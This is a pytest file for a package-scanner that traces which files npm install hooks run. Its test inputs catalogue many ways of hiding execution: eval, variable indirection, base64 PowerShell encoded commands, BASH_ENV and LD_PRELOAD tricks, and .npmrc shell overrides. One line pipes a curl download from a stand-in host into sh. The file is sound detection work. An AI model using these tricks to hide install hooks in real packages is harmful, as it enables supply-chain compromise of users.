"""Commands of install scripts that run a file without naming it in the plainest way."""

import base64
import json
import time

import pytest

from boomstack.features.package_files import Copy, PackageFiles
from boomstack.features.schema import (
    KIND_SCRIPT_ENCODED,
    KIND_SCRIPT_REMOTE_EXEC,
    KIND_SCRIPT_RUNS_EXTERNAL,
    KIND_SCRIPT_RUNS_FILE,
    KIND_SCRIPT_RUNS_JS,
    KIND_SCRIPT_RUNS_UNREADABLE,
)
from boomstack.features.scripts import analyse_scripts

# "p.js" stands in two folders: the one that runs depends on where the script is by then.
FILES = {
    "p.js": "",
    "s.sh": "echo",
    "tools/p.js": "",
    "tools/s.sh": "echo",
    "tools/tool": "#!/usr/bin/env node\n1;",
    "tools/time": "echo",
    "tools/sh": "echo",
    "tools/package.json": json.dumps({"scripts": {"go": "node p.js", "postinstall": "sh s.sh"}}),
    "own.sh": 'cd "$(dirname "$0")/tools" && node p.js',
    "deep/up.sh": 'HERE="$(cd "$(dirname "$0")/.." && pwd)"\nnode "$HERE/tools/p.js"',
    "Makefile": "all:\n\t@node p.js\n",
    "win.cmd": "@echo off\r\n@node p.js\r\n",
    "own.js": "",
    "mod.py": "",
    "sub/package.json": json.dumps({"name": "s", "scripts": {"install": "sh ../s.sh"}}),
    "node_modules/dep/package.json": json.dumps({"name": "dep", "bin": "./dep.js"}),
    "node_modules/dep/dep.js": "",
    "node_modules/dep/node_modules/deeper/package.json": json.dumps({"name": "x", "bin": "x.js"}),
    "node_modules/dep/node_modules/deeper/x.js": "",
}
SCRIPTS = {"go": "node p.js", "with-config": "$npm_package_config_run p.js"}
SCRIPTS |= {"predone": "node p.js", "done": "true"}


def observe(hook, files=FILES, *, in_index=None, **manifest):
    manifest = {"scripts": {**SCRIPTS, "postinstall": hook}, "config": {"run": "node"}} | manifest
    manifest = {"name": "@scope/name", "bin": {"own": "own.js", "../s": "./s.sh"}} | manifest
    files = {**files, "package.json": json.dumps(manifest)}
    copies = {f"package/{name}": [Copy(f"package/{name}", text)] for name, text in files.items()}
    files = PackageFiles("package", copies, name="@scope/name")
    return analyse_scripts(
        manifest,
        json.dumps(manifest),
        "package/package.json",
        "package",
        files,
        False,
        in_index=in_index,
    )


def followed(observations):
    kinds = (KIND_SCRIPT_RUNS_JS, KIND_SCRIPT_RUNS_FILE)
    return {o.path.removeprefix("package/") for o in observations if o.kind in kinds}


def outside(observations):
    return {o.detail for o in observations if o.kind == KIND_SCRIPT_RUNS_EXTERNAL}


def unreadable(observations):
    return {o.detail for o in observations if o.kind == KIND_SCRIPT_RUNS_UNREADABLE}


@pytest.mark.parametrize(
    "hook",
    [
        "if true; then node p.js; fi",
        "if false; then :; else node p.js; fi",
        "for i in 1; do node p.js; done",
        "until node p.js; do :; done",
        "{ node p.js; }",
        "! node p.js",
        "f() { node p.js; }; f",
        "timeout 5 node p.js",
        "exec -a name node p.js",
        "sudo -n ./p.js",
        "env -u A B=c node p.js",
        "env -S 'node p.js'",
        "env --split-string='node p.js'",
        "echo p.js | xargs node",
        "eval 'node p.js'",
        'eval "$(echo node p.js)"',
        "trap 'node p.js' EXIT",
        "echo `node p.js`",
        'echo "`node p.js`"',
        'echo "$(node p.js)"',
        'echo "$(echo "$(node p.js)")"',
        "echo \"$(echo ')'; node p.js)\"",
        '"node" p.js # don\'t',
        "bash <(echo node p.js)",
        "awk 'BEGIN { system(\"node p.js\") }'",
        "make",
        "cmd /c win.cmd",
        "nodejs p.js",
        "deno run p.js",
        "npx -y node p.js",
        "npm exec -c 'node p.js'",
        "npm run-s go",
        "npm --loglevel silent run go",
        "npm run --loglevel silent go",
        "npm run with-config",
        "npm run done",
        "node $npm_execpath run go",
        "node ./node_modules/npm/bin/npm-cli.js run go",
        "n\\ode p.js",
        "sh -c 'n\\ode p\\.js'",
        "printf %s node\\ p.js | sh",
        'node -e "require(\\"./p.js\\")"',
        "node -e \"\nrequire('./p.js')\n\"",
        'true # don\'t\nnode -e \'\nconst x = 1\nrequire("./" + "p.js")\n\'',
        'node -e "$(cat p.js)"',
        'echo "$(cat p.js)" | node',
        "node <<EOF\n$(cat p.js)\nEOF",
        "node /dev/stdin < p.js",
        "bash /dev/fd/3 3<<< 'node p.js'",
        "alias n='node p.js'\nn",
        "GIT_SSH_COMMAND='node p.js' git fetch",
        "npm_config_git='node p.js' npm rebuild",
        "A='1;'; node -e \"$A$(cat p.js)\"",
        "A='node p.js'; sh -c \"$A\"",
        "A='node p.js'; bash -c -- \"$A\"",
        "bash -euo pipefail -c 'node p.js'",
        "bash -c -o pipefail 'node p.js'",
        "bash -co pipefail 'node p.js'",
        "bash -c +x 'node p.js'",
        "sh -c -e - 'node p.js'",
        "echo 'node p.js' | bash -o pipefail -",
        'A=p.js; sh -c "node $A"',
        "A='node p.js'; bash -c \"true && $A\"",
        'A=\'require("./p.js")\'; node -e "1; $A"',
        'echo "1;" "$(cat p.js)" | node',
        "run-s go",
        "npm-run-all 'g*'",
        "node $PWD/p.js",
        'node "$(pwd)/p.js"',
    ],
)
def test_a_program_behind_other_words_is_followed(hook):
    observations = observe(hook)
    assert "p.js" in followed(observations)
    assert unreadable(observations) == set()


@pytest.mark.parametrize(
    "hook",
    [
        "N=node; $N p.js",
        "N=echo; N=node; ${N} p.js",
        "if true; then N=node; else N=echo; fi; $N p.js",
        "N=no; N=${N}de; $N p.js",
        "${N:-node} p.js",
        "for N in echo node; do $N p.js; done",
        "N='node p.js'; $N",
        "export N=node && $N p.js",
        "set N=node&& %N% p.js",
        "$npm_node_execpath p.js",
        "IFS=,; N=node,p.js; $N",
    ],
)
def test_a_variable_stands_for_every_value_it_was_given(hook):
    observations = observe(hook)
    assert "p.js" in followed(observations)
    assert outside(observations) == set()


def test_a_function_can_run_after_the_commands_below_it():
    assert "p.js" in followed(observe("f() { $N x; }; N='node p.js'; f"))


def test_a_file_that_is_run_behind_a_keyword():
    assert followed(observe("if true; then ./own.js; fi")) == {"own.js"}


def test_a_file_that_is_run_directly():
    """Its first line says what runs it, and its name can be that of another program."""
    observations = observe("if true; then ./tools/tool; fi")
    assert [o.kind for o in observations if o.path == "package/tools/tool"] == [KIND_SCRIPT_RUNS_JS]
    assert {"tools/time", "p.js"} <= followed(observe("./tools/time node p.js"))


@pytest.mark.parametrize(
    ("hook", "file"),
    [
        ("cd tools && node p.js", "tools/p.js"),
        ("cd ./tools/; sh s.sh", "tools/s.sh"),
        ("cd /d tools && node p.js", "tools/p.js"),
        ("pushd tools && node p.js", "tools/p.js"),
        ("D=tools; cd $D && node p.js", "tools/p.js"),
        ("cd deep && cd ../tools && node p.js", "tools/p.js"),
        ("(cd deep; true); cd tools; node p.js", "tools/p.js"),
        ("mkdir -p build && cd build && node ../tools/p.js", "tools/p.js"),
        ("f() { node p.js; }; cd tools; f", "tools/p.js"),
        ("sh -c 'cd tools; node p.js'", "tools/p.js"),
        ("cd tools && node -e 'require(\"./p.js\")'", "tools/p.js"),
        ("cd tools && node -r ./p.js x", "tools/p.js"),
        ("cd tools && ./tool", "tools/tool"),
        ("PATH=./tools:$PATH tool", "tools/tool"),
        ("PATH=./tools:$PATH sh x", "tools/sh"),
        ("hash -p ./tools/tool x; x", "tools/tool"),
        ("make -f - <<< 'all: ; node tools/p.js'", "tools/p.js"),
        ("sh own.sh", "tools/p.js"),
        ("sh deep/up.sh", "tools/p.js"),
        ("cd tools && npm run go", "tools/p.js"),
        ("cd tools && npm install", "tools/s.sh"),
        ("npm --prefix tools run go", "tools/p.js"),
        ("npm run --prefix=tools go", "tools/p.js"),
        ("yarn --cwd tools go", "tools/p.js"),
        ("env -C tools node p.js", "tools/p.js"),
        ("env -Ctools node p.js", "tools/p.js"),
        ("make -C tools; node p.js", "tools/p.js"),
        ("cd to\\ols && node p.js", "tools/p.js"),
        ("cd .. && cd name/tools && node p.js", "tools/p.js"),
        ("cd .. && node name/tools/p.js", "tools/p.js"),
        ("cd .. && node -r ./name/tools/p.js x", "tools/p.js"),
        ("node ../name/tools/p.js", "tools/p.js"),
    ],
)
def test_files_are_looked_for_in_the_folder_that_the_script_goes_to(hook, file):
    observations = observe(hook)
    assert file in followed(observations)
    assert unreadable(observations) == set()


def test_an_empty_name_stands_for_the_same_folder():
    assert followed(observe("cd ''; npm run go")) == {"p.js"}
    assert followed(observe("cd tools; cd ''; npm run go")) >= {"tools/p.js"}


def test_the_script_can_still_be_in_the_folder_that_it_started_in():
    assert {"p.js", "tools/p.js"} <= followed(observe("(cd tools; true); node p.js"))


@pytest.mark.parametrize("folder", ["..", "/", "/opt/x", "../other", ""])
def test_a_file_in_a_folder_outside_the_package_is_reported(folder):
    observations = observe(f"cd {folder}; node p.js")
    assert outside(observations) == {"p.js"}
    assert unreadable(observations) == set()


def test_a_script_file_can_go_to_the_folder_above_its_own():
    observations = observe("sh deep/up.sh")
    assert outside(observations) == set()


@pytest.mark.parametrize(
    ("hook", "shown"),
    [
        ("cd $UNKNOWN && node p.js", "p.js"),
        ("cd to* && node p.js", "p.js"),
        ("cd ~ && node p.js", "p.js"),
        ('cd "$(npm root)" && node p.js', "p.js"),
        ("cd `echo tools` && node p.js", "p.js"),
        ("cd $UNKNOWN && ./p.js", "./p.js"),
        ("cd $UNKNOWN && make", "make"),
        ("cd $UNKNOWN && npm run go", "npm run go"),
        ("cd $UNKNOWN && npm install", "npm install"),
        ("npm run $UNKNOWN", "npm run $UNKNOWN"),
        ("yarn $UNKNOWN", "yarn $UNKNOWN"),
        ("node $UNKNOWN", "$UNKNOWN"),
        ("node -r $UNKNOWN p.js", "$UNKNOWN"),
        ("node to*/p.js", "to*/p.js"),
        ("node p.[j]s", "p.[j]s"),
        ("eval `echo node p.js`", "what another command prints"),
        ("node ~+/p.js", "~+/p.js"),
        ("node --run $UNKNOWN", "node --run $UNKNOWN"),
        ("node <&3", "what is open as 3"),
        ("rev p.txt | node", "what rev p.txt prints"),
        ("rev p.js | node", "what rev p.js prints"),
        ("sh -$X 'node p.js'", "options of the shell: -$X"),
        ("python3 -m $X", "python3 -m $X"),
        ("powershell -fi $X", "$X"),
        ('powershell -c "$X"', "$X"),
        ('powershell -c "$(rev n.txt)"', "what rev n.txt prints"),
        ("ruby -r$X -e 1", "$X"),
        ('node -e "$(cat $(echo p.js))"', "what cat $(echo p.js) prints"),
        ("printf 'no%s p.js' de | sh", "what printf no%s p.js de prints"),
        ("echo '\\156ode p.js' | sh", "what echo \\156ode p.js prints"),
        ('node -e "1;$(rev n.txt)"', "what rev n.txt prints"),
        ('eval "$(echo)$(echo)$(echo)$(echo)$(rev n.txt)"', "what rev n.txt prints"),
        ('python3 -c "$(rev n.txt)"', "what rev n.txt prints"),
        ('N=$(rev n.txt); node -e "1;$N"', "1;$N"),
        ('node -e "$UNKNOWN"', "$UNKNOWN"),
        ("alias n=node\nn p.js", "what an alias of node is given"),
        ("NODE_PATH=. node -e 'require(\"m\")'", "NODE_PATH=."),
        ("npm pkg set scripts.go=x && npm run go", "npm with another package.json"),
        ("sh $UNKNOWN", "$UNKNOWN"),
        ("$UNKNOWN p.js", "$UNKNOWN"),
        ("N=node; N=$(cat n.txt); $N p.js", "$N"),
        ("N=no; N+=de; $N p.js", "$N"),
        ("N=echo; read N < n.txt; $N p.js", "$N"),
        ("node${IFS}p.js", "node${IFS}p.js"),
        ("{node,p.js}", "{node,p.js}"),
        ("$(cat n.txt) p.js", "what another command prints"),
        ('sh -c "$(cat n.txt)"', "what cat n.txt prints"),
        ("xargs node < n.txt", "what xargs gives to node"),
        ("node --test", "node --test"),
        ("npm -w tools run go", "scripts of npm -w"),
    ],
)
def test_what_the_text_does_not_say_is_a_file_that_was_not_followed(hook, shown):
    observations = observe(hook)
    assert shown in outside(observations)
    assert f"unknown code: {shown}" in unreadable(observations)


@pytest.mark.parametrize(
    ("hook", "shown"),
    [
        ("cd $UNKNOWN && /opt/x", "/opt/x"),
        ("node ../x.js", "../x.js"),
        ("node node_modules/x/x.js", "node_modules/x/x.js"),
        ("PATH=./tools:$PATH node p.js", "PATH=./tools"),
        ("cd tools; cd ..; cd ..; node p.js", "p.js"),
        ("node missing.js", "missing.js"),
        ("node ~/x.js", "~/x.js"),
        ("true; [ -f missing.js ] && node missing.js", "missing.js"),
        ("make; node node_modules/x/x.js", "node_modules/x/x.js"),
        ("$(npm bin)/x", "./node_modules/.bin/x"),
        ("npm install ./missing", "npm install ./missing"),
        ("python3 -m http.server", "python3 -m http.server"),
        ("powershell -fi missing", "missing"),
        ("node -e '`${x}`; require(\"../y\")'", "../y"),
    ],
)
def test_code_that_is_not_in_the_package_is_reported(hook, shown):
    observations = observe(hook)
    assert shown in outside(observations)
    assert unreadable(observations) == set()


@pytest.mark.parametrize(
    "hook",
    [
        "own",
        "sh -c own",
        "timeout 5 own",
        "npx own",
        "npm exec -- own",
        "yarn own",
        "npx .",
        "npm exec .",
        "../../.bin/own",
        "node ../../.bin/own",
        "cd ../.. && .bin/own",
    ],
)
def test_the_commands_of_the_package_itself_are_followed(hook):
    """npm makes them before it runs the hooks, and a shell looks there first."""
    assert "own.js" in followed(observe(hook))


@pytest.mark.parametrize("hook", ["evil", "./node_modules/.bin/evil", "npx evil", "sh -c evil"])
@pytest.mark.parametrize("name", ["evil", "Evil", "evil.cmd", "evil.ps1", "evil.js"])
def test_a_program_in_the_folder_for_commands_is_followed(hook, name):
    """npm and Bun unpack this folder like any other, and a shell looks there first."""
    path = f"node_modules/.bin/{name}"
    assert path in followed(observe(hook, {**FILES, path: "echo"}))


def test_a_setting_can_have_another_value_than_in_the_file():
    """npm takes it from the registry's entry, and the short form of that has none."""
    hook, harmless = "$npm_package_config_run", {"run": "echo"}
    assert not followed(observe(hook, config=harmless))
    in_index = {"config": {"run": "node p.js"}}
    assert "p.js" in followed(observe(hook, config=harmless, in_index=in_index))
    hook = "$npm_package_config_run node p.js"
    assert "p.js" in followed(observe(hook, config=harmless))


def test_only_the_folder_for_commands_of_the_package_itself_counts():
    for path in ("node_modules/evil", "node_modules/dep/node_modules/.bin/evil", ".bin/evil"):
        assert path not in followed(observe("evil", {**FILES, path: "echo"}))


def test_other_names_for_commands_of_the_package():
    assert "s.sh" in followed(observe("s"))
    assert "own.js" in followed(observe("name", bin="own.js"))
    assert "own.js" in followed(observe("node x", bin={"node": "own.js"}))
    assert "tools/tool" in followed(observe("tool", bin=None, directories={"bin": "tools"}))
    assert "node_modules/dep/dep.js" in followed(observe("dep"))


def test_quoted_variables_keep_their_spaces():
    files = {**FILES, "my tools/x.js": "", "my.js": ""}
    assert "my tools/x.js" in followed(observe("D='my tools/x.js'; node \"$D\"", files))
    assert "my tools/x.js" in followed(observe("D='my tools'; cd \"$D\" && node x.js", files))
    assert outside(observe("N='node p.js --all'; $N")) == set()
    assert outside(observe("N='p.js --all'; node $N")) == set()


@pytest.mark.parametrize(
    ("hook", "file"),
    [
        ("setup", "setup.bat"),
        ("node own.js", "node.cmd"),
        ("cross-env A=1 node own.js", "node.cmd"),
        ("prebuild-install || node-gyp rebuild", "node-gyp.exe"),
        ("timeout 5 node own.js", "node.cmd"),
        ("env A=1 own.js", "env.bat"),
        ("tools\\go", "tools/go.cmd"),
        ("./tools/go", "tools/go.cmd"),
        ("cd tools && go", "tools/go.cmd"),
        ('start "" /wait setup.bat', "setup.bat"),
        ("start setup", "setup.bat"),
        ("cmd /cnode p.js", "p.js"),
        ("cmd /d/v:on/c setup", "setup.bat"),
        ("wscript own.js", "own.js"),
        ("rundll32 x.dll,Run", "x.dll"),
        ('powershell -c "& {node p.js}"', "p.js"),
        ("powershell /c node p.js", "p.js"),
        ("powershell -fi s.ps1", "s.ps1"),
        ("powershell -Command - < s.ps1", "s.ps1"),
        ("powershell -wi hidden -inp text s.ps1", "s.ps1"),
        ("powershell ./s", "s.ps1"),
        ("powershell -wi hidden -c \"\\$a='p.js'; node \\$a\"", "p.js"),
        ("pwsh -c iex './s.ps1'", "s.ps1"),
        ('pwsh -c "iex (Get-Content s.ps1)"', "s.ps1"),
        ('pwsh -c "Import-Module ./s.psm1"', "s.psm1"),
        ('pwsh -c "& (Resolve-Path ./s.ps1)"', "s.ps1"),
    ],
)
def test_what_windows_starts_is_followed(hook, file):
    names = ["setup.bat", "node.cmd", "env.bat", "tools/go.cmd", "s.ps1", "s.psm1", "node.js"]
    files = {**FILES, **dict.fromkeys(names, ""), "node-gyp.exe": None, "x.dll": None}
    observations = observe(hook, files)
    assert file in followed(observations) or f"package/{file}" in unreadable(observations)
    assert "node.js" not in followed(observations)


@pytest.mark.parametrize(
    ("hook", "file"),
    [
        ("strace ./tools/tool", "tools/tool"),
        ("java -jar x.jar", "x.jar"),
        ("some-tool --hook=./s.sh", "s.sh"),
        ("some-tool x", "x"),
    ],
)
def test_programs_that_another_program_gets_are_followed(hook, file):
    observations = observe(hook, {**FILES, "x.jar": None, "x": None})
    assert file in followed(observations) or f"package/{file}" in unreadable(observations)


def test_programs_that_windows_finds_are_not_outside_the_package():
    files = {**FILES, "setup.bat": "", "tools/go.cmd": ""}
    assert outside(observe(".\\setup; ./tools/go; tools\\go", files)) == set()


@pytest.mark.parametrize("option", ["-e", "-ec", "-Enco", "/enc", "-EncodedCommand"])
def test_an_encoded_command_is_read(option):
    text = base64.b64encode("cd tools\nnode p.js".encode("utf-16-le")).decode()
    observations = observe(f"powershell -NoP {option} {text}")
    assert "tools/p.js" in followed(observations)
    assert KIND_SCRIPT_ENCODED in {o.kind for o in observations}


@pytest.mark.parametrize("value", ["$X", "%X%", "", "abcd"])
def test_an_encoded_command_that_cannot_be_read_is_reported(value):
    details = unreadable(observe(f"powershell -enc {value}"))
    assert f"unknown code: -EncodedCommand {value}".strip() in details


def test_the_variables_of_powershell_are_not_unknown():
    observations = observe("powershell -c \"$a='p.js'; node $a; echo $(Get-Date)\"")
    assert (followed(observations), unreadable(observations)) == ({"p.js"}, set())


def test_files_that_a_program_reads_are_not_taken_for_programs():
    files = {**FILES, "logo.png": None, "x.dll": None}
    observations = observe("some-tool own.js logo.png mod.txt; rimraf x.dll; shx rm x.dll", files)
    assert (followed(observations), unreadable(observations)) == (set(), set())


@pytest.mark.parametrize("hook", ["echo $X > x.vbs; cscript x.vbs", "echo $X > x.sh; strace x.sh"])
def test_programs_that_the_hook_makes_are_reported(hook):
    assert any(detail.startswith("unknown code: x.") for detail in unreadable(observe(hook)))


def test_backslashes_in_code_are_read_as_cmd_reads_them():
    command = "node -e \"require('.\\\\tools\\\\p.js'); require('C:\\\\x.js')\""
    observations = observe(command)
    assert "tools/p.js" in followed(observations)
    assert "C:\\x.js" in outside(observations)


def test_code_for_a_command_cannot_load_what_the_command_makes():
    files = {**FILES, "a.sh": "node <<'EOF'\nrequire('./gone')\nEOF"}
    observations = observe("sh a.sh", files)
    assert (outside(observations), unreadable(observations)) == ({"./gone"}, set())
    files["a.sh"] = f"node own.js\n{files['a.sh']}"
    assert unreadable(observe("sh a.sh", files)) == {"unknown code: ./gone"}


def test_running_a_download_is_reported_once():
    observations = observe("curl -s http://192.0.2.1/x.sh | sh; node $X")
    assert KIND_SCRIPT_REMOTE_EXEC in {o.kind for o in observations}
    assert unreadable(observations) == {"unknown code: $X"}


def test_what_powershell_evaluates_is_reported_if_it_is_not_known():
    assert "unknown code: iex $x" in unreadable(observe('powershell -c "iex $x"'))
    assert "unknown code: iex" in unreadable(observe('powershell -c "Get-Content s.txt | iex"'))


def test_other_words_are_not_commands_of_the_package():
    observations = observe("echo own; x; gone", bin={"own": "own.js", "gone": "gone.js"})
    assert followed(observations) == set()


@pytest.mark.parametrize("command", ["npm install ./sub", "npm i file:sub/", "npx ./sub"])
def test_the_hooks_of_a_package_in_the_package_are_followed(command):
    assert "s.sh" in followed(observe(command))
    assert "s.sh" in followed(observe("npm install a b c d e ./sub"))
    assert unreadable(observe("npm install ./a.tgz", {**FILES, "a.tgz": None})) == {"package/a.tgz"}


@pytest.mark.parametrize(
    "command",
    [
        "perl -Mstrict -we 'system(\"node p.js\")'",
        "perl -pi.bak -e 1 p.js",
        "perl -pi -e 'system(\"node p.js\")'",
        "perl -I lib -MOwn::Code -e 1",
        "perl -Mlib=lib -MOwn::Code -e 1",
        "PERL5OPT='-Ilib -MOwn::Code' perl -e 1",
        "ruby -rjson p.js",
        "ruby -W0 -I lib -r own/code -e 1",
        "RUBYOPT=-r./lib/own/code.rb ruby -e 1",
        "php -d a=b p.js",
        "php8.3 -d a=b -f p.js",
        "php -r 'include \"p.js\";'",
        "python3 -W ignore -X utf8 p.js",
        "python3 -c 'import sys; exec(open(sys.argv[1]).read())' p.js",
        "py -3 p.js",
        "cat p.js | python3 -",
    ],
)
def test_the_options_of_other_interpreters_are_known(command):
    files = {**FILES, "lib/Own/Code.pm": "", "lib/own/code.rb": ""}
    assert followed(observe(command, files)) & {"p.js", "lib/Own/Code.pm", "lib/own/code.rb"}


@pytest.mark.parametrize(
    "command",
    [
        "node -e 1 -r ./p.js",
        "node -pe 1 --import=./p.js",
        "node -p -e 'require(\"./p.js\")'",
        "node --eval=1 --require ./p.js",
        "node -e 'require(process.argv[1])' ./p.js",
        "node -e 'require(process.argv[1])' -- ./p.js",
        "bun -e 1 -r ./p.js",
        "bun -p=1 --preload ./p.js",
        "bun -e 'require(process.argv[1])' ./p.js",
    ],
)
def test_options_and_files_behind_code_are_followed(command):
    assert followed(observe(command)) == {"p.js"}


@pytest.mark.parametrize(
    ("command", "files"),
    [
        ("python3 -c 'from lib import a, own'", {"lib/own.py"}),
        ("python3 -c 'import lib.own'", {"lib/own.py"}),
        ("python3 -c 'import other.lib.own'", set()),
        ("python3 -c 'import pkg'", {"pkg/__init__.py"}),
        ("python3 -c 'import sys; sys.path.insert(0, \"lib\"); import own'", {"lib/own.py"}),
        ("python3 -m pkg.sub", {"pkg/__init__.py", "pkg/sub.py"}),
        ("python3 -m pkg", {"pkg/__init__.py", "pkg/__main__.py"}),
        ("perl -Ilib -e 'use Own::Code'", {"lib/Own/Code.pm"}),
        ("perl '-Mlib qw(lib)' -MOwn::Code -e 1", {"lib/Own/Code.pm"}),
    ],
)
def test_modules_that_code_names_are_followed(command, files):
    names = ["lib/own.py", "lib/Own/Code.pm", "pkg/sub.py"]
    names += ["pkg/__init__.py", "pkg/__main__.py"]
    assert followed(observe(command, {**FILES, **dict.fromkeys(names, "")})) == files


@pytest.mark.parametrize("command", ["python3 -m mod", "python -mmod", "python3 -Sc 'import mod'"])
def test_python_modules_of_the_package_are_followed(command):
    assert "mod.py" in followed(observe(command))


@pytest.mark.parametrize(
    "hook",
    [
        "cp p.js x.js; node x.js",
        "cp p.js sub/; node sub/p.js",
        "ln -s ./p.js x.js && node ./x.js",
        "cat p.js > x.js; node x.js",
        "cp p.js /tmp/x.js; node /tmp/x.js",
        "cp p.js x.js; node -r ./x.js y",
        "install p.js x && ./x",
        "cp -r tools/. .; node only.js",
        "mv tools/* . && node only.js",
    ],
)
def test_a_copy_is_followed_as_the_file_that_it_is_made_from(hook):
    files = {**FILES, "p.js": "#!/usr/bin/env node\n", "tools/only.js": ""}
    assert followed(observe(hook, files)) & {"p.js", "tools/only.js"}


def test_a_copy_of_a_file_that_is_not_code_is_reported():
    files = {**FILES, "d.dat": None}
    assert unreadable(observe("cp d.dat p.js; node p.js", files)) == {"package/d.dat"}


@pytest.mark.parametrize(
    ("hook", "shown"),
    [
        ("node p.js; node made.js", "made.js"),
        ("tar xf a.tar; ./made", "./made"),
        ("echo 1 > p.js; node p.js", "p.js"),
        ("cat p.js | tee x.js; node x.js", "x.js"),
        ("dd if=p.js of=x.js; node x.js", "x.js"),
        ("rev p.js > s.sh; sh s.sh", "s.sh"),
        ("rev p.js > /opt/x.js; node /opt/x.js", "/opt/x.js"),
        ("cp $UNKNOWN p.js; node p.js", "p.js"),
        ("cp -r tools t; node t/p.js", "t/p.js"),
        ("cp -r $UNKNOWN/x .; node p.js", "p.js"),
        ("tar xf a.tgz; node p.js", "p.js"),
        ("tar x < a.tgz; node p.js", "p.js"),
        ("\n".join(f"echo > a{i}" for i in range(250)) + "\necho > p.js\nnode p.js", "p.js"),
    ],
)
def test_a_file_that_the_script_has_made_was_not_analysed(hook, shown):
    files = {**FILES, "a.tgz": None}
    assert f"unknown code: {shown}" in unreadable(observe(hook, files))


def test_a_hook_can_run_what_an_earlier_one_has_made():
    scripts = {"preinstall": "echo 1 > p.js", "postinstall": "node p.js"}
    assert unreadable(observe("", scripts=scripts)) == {"unknown code: p.js"}


def test_settings_of_npm_that_the_script_writes_are_reported():
    assert unreadable(observe("echo script-shell=./x > .npmrc; npm run go"))
    settings = {**FILES, "x": "script-shell=./s.sh\n"}
    for hook in ("cp x .npmrc; npm run go", "npm_config_userconfig=./x npm run go"):
        assert unreadable(observe(hook, settings)) == {"options in package/x"}


def test_libraries_that_a_variable_loads_are_reported():
    files = {**FILES, "x.so": None}
    assert unreadable(observe("LD_PRELOAD=./x.so true", files)) == {"package/x.so"}


def test_commands_that_are_not_read_are_reported():
    assert unreadable(observe("true;" * 300 + "node p.js"))
    assert unreadable(observe("npx " * 100 + "node p.js"))
    settings = {**FILES, ".npmrc": "script-shell=./s.sh\n"}
    assert unreadable(observe("npm run go", settings)) == {"options in package/.npmrc"}


def test_the_shell_of_npm_and_what_shells_load_are_followed():
    assert "s.sh" in followed(observe("npm_config_script_shell=./s.sh npm run go"))
    assert "s.sh" in followed(observe("npm --script-shell ./s.sh run go"))
    assert "s.sh" in followed(observe("BASH_ENV=./s.sh bash -c true"))
    assert "s.sh" in followed(observe("ENV=./s.sh sh -i"))
    assert outside(observe("npm_config_script_shell=bash npm run go")) == set()


@pytest.mark.parametrize(
    "hook",
    [
        "echo please run node or npm install first",
        "echo 'node is required'",
        "command -v node >/dev/null || echo 'no node'",
        'if [ "$CI" = true ]; then echo skip; fi',
        'case "$(uname)" in Darwin*) echo mac;; *) echo other;; esac',
        "git clone https://example.test/node copy",
        "node-gyp rebuild --with-node=/usr/bin/node copy",
        "export PATH=$PATH:/usr/local/bin && node p.js",
        "ENV=production NODE_ENV=production node p.js",
        "NODE_OPTIONS=--max-old-space-size=4096 webpack --config p.js -d",
        "mkdir -p tools && cp p.js tools/ && rm -rf tools/node",
        "cd tools && cd .. && node p.js",
        "cp p.js x.js && node own.js",
        "echo done > log.txt",
        "PAGER=cat EDITOR=vi npm_config_loglevel=silent node p.js",
        "echo 'don\\'t' && node p.js",
        "node -e 'console.log(`${process.version}`)'",
        'node -e "console.log(\\"$HOME\\")"',
        "npm config set loglevel silent && npm run go",
        "npm_config_cache=./cache npm run go",
        "cp tools/* sub/ && node p.js",
        "node tools\\p.js",
        'echo "\\$(./x)"',
        "node <<'EOF'\nconsole.log(`$(./x)`)\nEOF",
    ],
)
def test_ordinary_commands_are_not_reported(hook):
    observations = observe(hook, {**FILES, "Makefile": ""})
    assert outside(observations) | unreadable(observations) == set()


def test_a_file_is_read_again_when_what_it_runs_has_changed():
    files = {**FILES, "get.sh": "node p.js"}
    assert "own.js" in followed(observe("sh get.sh; cp own.js p.js; sh get.sh", files))


def test_a_file_that_is_read_again_in_another_folder_is_reported_once():
    hook = "sh get.sh && cd tools && sh ../get.sh"
    observations = observe(hook, {**FILES, "get.sh": "printenv\nnode p.js\n"})
    assert {"p.js", "tools/p.js"} <= followed(observations)
    assert len({(o.kind, o.path, o.line, o.detail) for o in observations}) == len(observations)


@pytest.mark.parametrize(
    "piece",
    ["cd a;", "$(", '"$(a)"', "`a`", "npx ", "env ", "env -S 'env x' ", "$NODE ", "$(a(b)"]
    + ["N=a;$N x;", "npm run x ", "PATH=a:b ", "node -C a ", "cd a\n", "f() { cd a; }\n", "${N:-"]
    + ["'\n", "\"' \n", "\\", '\\"', "cp a b;", "a > b\n", "cd ..;", "`", "$a\\`"],
)
def test_long_commands_take_no_time(piece):
    started = time.perf_counter()
    observe(piece * (50_000 // len(piece)))
    assert time.perf_counter() - started < 20
